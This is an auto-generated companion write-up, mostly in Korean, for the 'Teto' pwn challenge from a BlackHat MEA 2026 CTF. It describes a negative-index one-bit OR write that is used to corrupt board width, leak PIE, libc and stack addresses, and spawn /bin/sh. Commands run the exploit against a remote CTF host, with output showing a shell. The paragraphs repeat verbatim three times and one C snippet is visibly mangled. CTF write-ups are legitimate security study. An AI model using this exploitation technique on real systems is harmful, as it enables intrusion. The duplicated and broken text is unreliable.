# Teto

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-28F937D0FAB40C91`
> Repository: stack1245/BlackHat-MEA-Qualification-CTF-2026
> Original path: pwn/Teto/analysis/original-write-up.md
> Source: https://github.com/stack1245/BlackHat-MEA-Qualification-CTF-2026/blob/5107c93777bb3294eaabd5caa4ee6f2b2e569b08/pwn/Teto/analysis/original-write-up.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** BlackHat MEA Qualification CTF 2026
**Difficulty:** 

## Description

set_cell()이 y == -1인 셀을 허용하면서 음수 인덱스를 계산하는 것이 핵심 취약점이다. 천장 압력 상태에서 세로 I 블록의 entry kick을 유도하면 Game.stage 기준 임의 위치에 한 비트를 OR로 세우는 primitive를 얻는다. 이를 이용해 너비를 변조하고 PIE/libc/스택 주소를 누출한 뒤, 여러 게임에 걸쳐 스택 프레임을 조작해 posix_spawn("/bin/sh", ...) 경로로 진입했다. 최종 원격 익스플로잇은 팀 공동 풀이 결과를 바탕으로 재현 가능한 형태로 정리했으며, 통합 Windows venv에서도 원격 실행할 수 있도록 glibc 난수열 생성기를 순수 Python으로 구현했다.

## Concept

set_cell()이 y == -1인 셀을 허용하면서 음수 인덱스를 계산하는 것이 핵심 취약점이다. 천장 압력 상태에서 세로 I 블록의 entry kick을 유도하면 Game.stage 기준 임의 위치에 한 비트를 OR로 세우는 primitive를 얻는다. 이를 이용해 너비를 변조하고 PIE/libc/스택 주소를 누출한 뒤, 여러 게임에 걸쳐 스택 프레임을 조작해 posix_spawn("/bin/sh", ...) 경로로 진입했다. 최종 원격 익스플로잇은 팀 공동 풀이 결과를 바탕으로 재현 가능한 형태로 정리했으며, 통합 Windows venv에서도 원격 실행할 수 있도록 glibc 난수열 생성기를 순수 Python으로 구현했다.

## Objective

Reproduce the documented solution for Teto and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1: 음수 인덱스 one-bit OR write
- Step 1: 음수 인덱스 one-bit OR write (command 2)
- Step 1: 음수 인덱스 one-bit OR write (command 3)
- Step 3: 재현

## Tools

python, pwntools

## Phases

### analysis: Step 1: 음수 인덱스 one-bit OR write

Game에서 stage 바로 앞에는 score, height, width가 있다. 문제의 set_cell()은 y < -1만 거부한다. 정상 보드의 행 크기인 ROW_BYTES == 2를 사용하므로 y == -1이면 다음 쓰기가 발생한다. 보드에 60칸 이상 쌓이면 top_pressure()가 활성화된다. 이때 생성 직후 y == -2인 I 블록을 세로로 회전하면 특별한 {0, -2} kick으로 y == -4에 고정된다. 세로 I 블록의 맨 아래 셀만 y == -1이 되어 위 식을 통과한다. 따라서 수평 위치 x를 조절해 원하는 오프셋의 원하는 0 비트를 1로 바꿀 수 있다. 쓰기는 OR 연산이므로 이미 1인 비트를 0으로 되돌릴 수는 없다. 먼저 초기 너비 10의 비트를 차례로 세워 width = 74, 이어서 width = 90으로 만든다. 렌더러의 get_cell()은 변조된 너비에서 계산한 동적 stride를 사용하지만 실제 stage는 행당 2바이트뿐이다. 너비 90에서는

```c
typedef struct {
    uint32_t score;
    uint16_t height;
    uint16_t width;
    uint8_t stage[STAGE_BYTES];
} Game;
```

### analysis: Step 1: 음수 인덱스 one-bit OR write (command 2)

Game에서 stage 바로 앞에는 score, height, width가 있다. 문제의 set_cell()은 y < -1만 거부한다. 정상 보드의 행 크기인 ROW_BYTES == 2를 사용하므로 y == -1이면 다음 쓰기가 발생한다. 보드에 60칸 이상 쌓이면 top_pressure()가 활성화된다. 이때 생성 직후 y == -2인 I 블록을 세로로 회전하면 특별한 {0, -2} kick으로 y == -4에 고정된다. 세로 I 블록의 맨 아래 셀만 y == -1이 되어 위 식을 통과한다. 따라서 수평 위치 x를 조절해 원하는 오프셋의 원하는 0 비트를 1로 바꿀 수 있다. 쓰기는 OR 연산이므로 이미 1인 비트를 0으로 되돌릴 수는 없다. 먼저 초기 너비 10의 비트를 차례로 세워 width = 74, 이어서 width = 90으로 만든다. 렌더러의 get_cell()은 변조된 너비에서 계산한 동적 stride를 사용하지만 실제 stage는 행당 2바이트뿐이다. 너비 90에서는

```c
int idx = y * ROW_BYTES + (x >> 3);
g->stage[idx] |= 1u stage[-2 + (x >> 3)] |= 1u << (x & 7);
```

### analysis: Step 1: 음수 인덱스 one-bit OR write (command 3)

Game에서 stage 바로 앞에는 score, height, width가 있다. 문제의 set_cell()은 y < -1만 거부한다. 정상 보드의 행 크기인 ROW_BYTES == 2를 사용하므로 y == -1이면 다음 쓰기가 발생한다. 보드에 60칸 이상 쌓이면 top_pressure()가 활성화된다. 이때 생성 직후 y == -2인 I 블록을 세로로 회전하면 특별한 {0, -2} kick으로 y == -4에 고정된다. 세로 I 블록의 맨 아래 셀만 y == -1이 되어 위 식을 통과한다. 따라서 수평 위치 x를 조절해 원하는 오프셋의 원하는 0 비트를 1로 바꿀 수 있다. 쓰기는 OR 연산이므로 이미 1인 비트를 0으로 되돌릴 수는 없다. 먼저 초기 너비 10의 비트를 차례로 세워 width = 74, 이어서 width = 90으로 만든다. 렌더러의 get_cell()은 변조된 너비에서 계산한 동적 stride를 사용하지만 실제 stage는 행당 2바이트뿐이다. 너비 90에서는

```python
main_ret     = partial_qword(leak_rows, 0x60)
pie_ret      = partial_qword(leak_rows, 0x40)
call_main_rbp = partial_qword(leak_rows, 0x58)

libc  = main_ret - 0x2A1CA
pie   = pie_ret  - 0x2E69
stage = call_main_rbp - 0xF8
```

### analysis: Step 3: 재현

검증 환경은 Python 3.12.10, pwntools 4.15.0, Ubuntu glibc 2.39였다. 저장소 루트의 통합 venv에서 아래처럼 실행한다. pwn/Teto/exploit.py는 독립 실행 코드인 pwn/Teto/solver/solve.py를 호출하는 기준 진입점이다. 포트가 교체되면 PORT 값만 바꾸면 된다. Linux/WSL에서는 다음 명령도 동일하다. 기준 진입점 전체 코드는 다음과 같다. 동봉한 ELF를 WSL에서 TCP로 노출한 뒤 같은 Windows 통합 venv로 실행한 검증 결과는 다음과 같다. 일반 로컬 ASLR에서는 호환되는 OR-only 레이아웃이 나올 때까지 재접속했으며, 18번째 연결에서 성공했다.

```bash
.\.venv\Scripts\python.exe .\pwn\Teto\exploit.py HOST=tcp.flagyard.com PORT=14121 CONNECTIONS=12
```

**Expected:** [+] attempt 18: libc=0x782be965e000 pie=0x60d8c643a000 ... target=27/33
[*] sending 218,253 bytes for 25 batched games
[*] remote output=9,002 bytes, game_overs=24, send_error=None
REMOTE_PWNED
uid=1000(user) gid=1000(user) groups=1000(user),27(sudo)
<REDACTED_FLAG>

### analysis: Step 3: 재현 (command 2)

검증 환경은 Python 3.12.10, pwntools 4.15.0, Ubuntu glibc 2.39였다. 저장소 루트의 통합 venv에서 아래처럼 실행한다. pwn/Teto/exploit.py는 독립 실행 코드인 pwn/Teto/solver/solve.py를 호출하는 기준 진입점이다. 포트가 교체되면 PORT 값만 바꾸면 된다. Linux/WSL에서는 다음 명령도 동일하다. 기준 진입점 전체 코드는 다음과 같다. 동봉한 ELF를 WSL에서 TCP로 노출한 뒤 같은 Windows 통합 venv로 실행한 검증 결과는 다음과 같다. 일반 로컬 ASLR에서는 호환되는 OR-only 레이아웃이 나올 때까지 재접속했으며, 18번째 연결에서 성공했다.

```bash
.venv/bin/python pwn/Teto/exploit.py HOST=tcp.flagyard.com PORT=14121 CONNECTIONS=12
```

**Expected:** [+] attempt 18: libc=0x782be965e000 pie=0x60d8c643a000 ... target=27/33
[*] sending 218,253 bytes for 25 batched games
[*] remote output=9,002 bytes, game_overs=24, send_error=None
REMOTE_PWNED
uid=1000(user) gid=1000(user) groups=1000(user),27(sudo)
<REDACTED_FLAG>

### analysis: Step 3: 재현 (command 3)

검증 환경은 Python 3.12.10, pwntools 4.15.0, Ubuntu glibc 2.39였다. 저장소 루트의 통합 venv에서 아래처럼 실행한다. pwn/Teto/exploit.py는 독립 실행 코드인 pwn/Teto/solver/solve.py를 호출하는 기준 진입점이다. 포트가 교체되면 PORT 값만 바꾸면 된다. Linux/WSL에서는 다음 명령도 동일하다. 기준 진입점 전체 코드는 다음과 같다. 동봉한 ELF를 WSL에서 TCP로 노출한 뒤 같은 Windows 통합 venv로 실행한 검증 결과는 다음과 같다. 일반 로컬 ASLR에서는 호환되는 OR-only 레이아웃이 나올 때까지 재접속했으며, 18번째 연결에서 성공했다.

```python
#!/usr/bin/env python3
"""Canonical launcher for the verified Teto exploit."""

from pathlib import Path
import runpy
import sys

SOLUTION = Path(__file__).resolve().parent / "solver"
ENTRYPOINT = SOLUTION / "solve.py"

if not ENTRYPOINT.is_file():
    raise SystemExit(f"missing teammate solution: {ENTRYPOINT}")

sys.path.insert(0, str(SOLUTION))
runpy.run_path(str(ENTRYPOINT), run_name="__main__")
```

**Expected:** [+] attempt 18: libc=0x782be965e000 pie=0x60d8c643a000 ... target=27/33
[*] sending 218,253 bytes for 25 batched games
[*] remote output=9,002 bytes, game_overs=24, send_error=None
REMOTE_PWNED
uid=1000(user) gid=1000(user) groups=1000(user),27(sudo)
<REDACTED_FLAG>

## Source

- Repository: `stack1245/BlackHat-MEA-Qualification-CTF-2026`
- Path: `pwn/Teto/analysis/original-write-up.md`
- Commit: `5107c93777bb3294eaabd5caa4ee6f2b2e569b08`
- URL: https://github.com/stack1245/BlackHat-MEA-Qualification-CTF-2026/blob/5107c93777bb3294eaabd5caa4ee6f2b2e569b08/pwn/Teto/analysis/original-write-up.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
